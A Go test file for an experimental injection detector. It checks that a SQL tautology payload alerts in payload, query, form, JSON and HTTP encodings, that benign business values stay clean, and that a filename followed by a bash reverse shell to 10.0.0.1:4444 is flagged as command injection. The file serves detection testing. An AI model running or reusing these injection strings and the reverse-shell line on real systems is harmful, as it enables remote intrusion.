//go:build minirehs_regions

package secvec_tests

import (
	"testing"

	"github.com/yaklang/minirehs/morpheme"
	"github.com/yaklang/secvec"
)

func TestCrossInputModeStructuralConsistency(t *testing.T) {
	eng, err := secvec.NewExperimentalMorphemeEngine(nil)
	if err != nil {
		t.Fatalf("NewExperimentalMorphemeEngine: %v", err)
	}
	mws := morpheme.NewWorkspace()
	var hws secvec.HTTPRegionWorkspace
	defer hws.Close()

	// 1. Isomorphic breakout predicate with novel numbers/arithmetic across ALL 5 input modes!
	modes := []struct {
		mode  string
		input string
	}{
		{"payload", "4091' OR 17+25=42--"},
		{"query", "id=4091%27%20OR%2017%2B25%3D42--"},
		{"form", "id=4091%27+OR+17%2B25%3D42--"},
		{"json", `{"id":"4091' OR 17+25=42--"}`},
		{"http", "POST /api/orders HTTP/1.1\r\nHost: example.test\r\nContent-Type: application/json\r\nContent-Length: 29\r\n\r\n{\"id\":\"4091' OR 17+25=42--\"}"},
	}

	for _, tc := range modes {
		framed, err := secvec.FrameModeBytes(tc.mode, tc.input)
		if err != nil {
			t.Fatalf("FrameModeBytes(%s): %v", tc.mode, err)
		}
		out, err := eng.EvaluateInto(tc.mode, framed, secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, &hws)
		if err != nil {
			t.Fatalf("EvaluateInto(%s): %v", tc.mode, err)
		}
		if !out.DetectorAlert || out.Family != secvec.ClassSQLi {
			t.Fatalf("cross-mode inconsistency on %s (%q): got Alert=%v Family=%q Basis=%q",
				tc.mode, tc.input, out.DetectorAlert, out.Family, out.Basis)
		}
	}

	// 2. Benign ordinary business values MUST stay clean (Alert=false) across ALL 5 input modes!
	benignModes := []struct {
		mode  string
		input string
	}{
		{"payload", "订单查询 2026-12-23 金额 1280.50 元"},
		{"query", "q=%E8%AE%A2%E5%8D%95%E6%9F%A5%E8%AF%A2&amount=1280.50"},
		{"form", "product=wireless+keyboard&qty=2&price=199.00"},
		{"json", `{"product":"wireless keyboard","qty":2,"formula":"1 + 1 = 2"}`},
		{"http", "GET /api/items?page=1&sort=created_at HTTP/1.1\r\nHost: example.test\r\n\r\n"},
	}

	for _, tc := range benignModes {
		framed, err := secvec.FrameModeBytes(tc.mode, tc.input)
		if err != nil {
			t.Fatalf("FrameModeBytes(%s): %v", tc.mode, err)
		}
		out, err := eng.EvaluateInto(tc.mode, framed, secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, &hws)
		if err != nil {
			t.Fatalf("EvaluateInto(%s): %v", tc.mode, err)
		}
		if out.DetectorAlert {
			t.Fatalf("false positive on benign %s (%q): Family=%q Basis=%q",
				tc.mode, tc.input, out.Family, out.Basis)
		}
	}
}

func TestHTTPMultiFieldTransportIsolationNoCrossFieldFalseConcat(t *testing.T) {
	eng, err := secvec.NewExperimentalMorphemeEngine(nil)
	if err != nil {
		t.Fatalf("NewExperimentalMorphemeEngine: %v", err)
	}
	mws := morpheme.NewWorkspace()
	var hws secvec.HTTPRegionWorkspace
	defer hws.Close()

	// Two adjacent HTTP query parameters: a="1' OR 1" and b="=1--"
	// Neither parameter alone is a valid tautology predicate, and TransportBoundary
	// forbids concatenating param `a` and param `b` into `1' OR 1=1--`!
	framed, err := secvec.FrameModeBytes("query", "note=hello&math_left=1%2B&math_right=2%3D3")
	if err != nil {
		t.Fatal(err)
	}
	out, err := eng.EvaluateInto("query", framed, secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, &hws)
	if err != nil {
		t.Fatal(err)
	}
	if out.SidecarVec[morpheme.DimTruthConstantTrue] != 0 {
		t.Fatalf("cross-HTTP-field false concatenation detected: TruthConstantTrue=%v",
			out.SidecarVec[morpheme.DimTruthConstantTrue])
	}
}

func TestPureSingleFilenameDecollisionWithoutBlindTechDocBypass(t *testing.T) {
	eng, err := secvec.NewExperimentalMorphemeEngine(nil)
	if err != nil {
		t.Fatal(err)
	}
	mws := morpheme.NewWorkspace()

	// Known B0 CMDi false positive from baseline report: "image_001.png"
	outB5, err := eng.EvaluateInto("payload", []byte("image_001.png"), secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, nil)
	if err != nil {
		t.Fatal(err)
	}
	if outB5.DetectorAlert {
		t.Fatalf("expected pure filename 'image_001.png' not to alert in B5, got Family=%q Basis=%q",
			outB5.Family, outB5.Basis)
	}

	// Real command execution with filename MUST still alert!
	outAttack, err := eng.EvaluateInto("payload", []byte("image_001.png; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"), secvec.AblationB5SemanticVector, morpheme.RouteHybridBC, mws, nil)
	if err != nil {
		t.Fatal(err)
	}
	if !outAttack.DetectorAlert {
		t.Fatalf("expected command injection after filename to alert!")
	}
}
